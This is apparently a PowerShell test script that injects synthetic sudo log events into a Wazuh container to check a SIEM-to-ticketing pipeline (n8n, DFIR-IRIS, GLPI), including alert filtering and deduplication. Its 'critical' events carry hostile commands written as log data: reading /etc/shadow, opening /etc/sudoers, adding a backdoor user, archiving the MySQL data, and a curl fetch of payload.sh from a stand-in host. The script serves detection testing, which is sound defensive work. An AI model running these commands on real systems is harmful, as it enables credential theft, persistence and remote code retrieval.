$ErrorActionPreference = "Stop"
$inicio = Get-Date
Write-Host "=== Iniciando Prueba de Concepto SysNova (20 eventos reales en Wazuh) ===" -ForegroundColor Cyan
Write-Host "Hora de inicio: $($inicio.ToString('HH:mm:ss'))"

function Send-WazuhLog {
    param([string]$Line)
    $Line | docker exec -i single-node-wazuh.manager-1 tee -a /var/log/sysnova_test.log | Out-Null
}

# 1) 12 eventos de baja severidad (Regla 5401, Nivel 5 -> deben descartarse en n8n)
Write-Host "`n[1/3] Enviando 12 eventos de baja severidad (Regla 5401, Nivel 5)..." -ForegroundColor Yellow
for ($i = 1; $i -le 12; $i++) {
    $ts = (Get-Date).ToString("MMM dd HH:mm:ss", [System.Globalization.CultureInfo]::InvariantCulture)
    $line = "$ts srv-haak-demo sudo: analista$i : 1 incorrect password attempt ; TTY=pts/0 ; PWD=/home/analista$i ; USER=root ; COMMAND=/bin/ls"
    Send-WazuhLog $line
    Write-Host "  -> Evento bajo #$i enviado"
    Start-Sleep -Milliseconds 1200
}

# 2) 6 eventos criticos unicos (Regla 5404, Nivel 10 -> deben crear 6 casos IRIS + 6 tickets GLPI)
Write-Host "`n[2/3] Enviando 6 eventos criticos unicos (Regla 5404, Nivel 10)..." -ForegroundColor Red
$criticosEnviados = @()
$comandos = @(
    "/bin/cat /etc/shadow",
    "/usr/bin/passwd root",
    "/bin/chmod 777 /etc/sudoers",
    "/usr/sbin/useradd backdoor",
    "/bin/tar -czf /tmp/db.tar.gz /var/lib/mysql",
    "/usr/bin/curl http://malicioso.test/payload.sh"
)
for ($j = 1; $j -le 6; $j++) {
    $ts = (Get-Date).ToString("MMM dd HH:mm:ss", [System.Globalization.CultureInfo]::InvariantCulture)
    $cmd = $comandos[$j - 1]
    $line = "$ts srv-pagos-0$j sudo: intruso$j : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=$cmd"
    Send-WazuhLog $line
    $criticosEnviados += $line
    Write-Host "  -> Evento critico unico #$j enviado ($cmd)"
    Start-Sleep -Milliseconds 1500
}

# 3) 2 eventos criticos duplicados exactos (ventana <60s -> n8n debe suprimirlos sin duplicar tickets)
Write-Host "`n[3/3] Enviando 2 eventos criticos duplicados (prueba de deduplicacion)..." -ForegroundColor Magenta
Send-WazuhLog $criticosEnviados[4]
Write-Host "  -> Duplicado #1 enviado"
Start-Sleep -Milliseconds 1500
Send-WazuhLog $criticosEnviados[5]
Write-Host "  -> Duplicado #2 enviado"

$fin = Get-Date
$duracion = [math]::Round(($fin - $inicio).TotalSeconds, 2)
Write-Host "`n=== Lote completado en $duracion segundos ===" -ForegroundColor Green
Write-Host "Espera 10 segundos y revisa: n8n (Executions), DFIR-IRIS (Cases) y GLPI (Tickets)."